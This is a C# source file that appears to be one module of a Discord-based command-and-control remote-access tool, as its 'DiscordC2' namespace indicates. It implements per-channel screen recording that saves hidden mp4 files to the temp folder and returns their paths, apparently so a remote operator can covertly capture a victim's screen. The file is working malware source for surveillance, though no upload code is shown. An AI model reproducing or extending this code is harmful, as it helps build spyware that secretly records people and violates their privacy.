using ScreenRecorderLib;
using System;
using System.Collections.Generic;
using System.IO;

namespace DiscordC2
{
    public static class ScreenRecorder
    {
        private static readonly Dictionary<ulong, Recorder> _recorders = new Dictionary<ulong, Recorder>();
        private static readonly Dictionary<ulong, string> _filePaths = new Dictionary<ulong, string>();

        public static bool IsRecording(ulong channelId)
        {
            return _recorders.ContainsKey(channelId);
        }

        public static void Start(ulong channelId)
        {
            if (IsRecording(channelId))
            {
                return;
            }

            string filePath = Path.Combine(Path.GetTempPath(), $"{Guid.NewGuid()}.mp4");
            var rec = Recorder.CreateRecorder();
            rec.Record(filePath);

            _recorders[channelId] = rec;
            _filePaths[channelId] = filePath;
        }

        public static string Stop(ulong channelId)
        {
            if (!IsRecording(channelId))
            {
                return null;
            }

            var rec = _recorders[channelId];
            string filePath = _filePaths[channelId];

            rec.Stop();
            rec.Dispose();

            _recorders.Remove(channelId);
            _filePaths.Remove(channelId);

            return filePath;
        }
    }
}
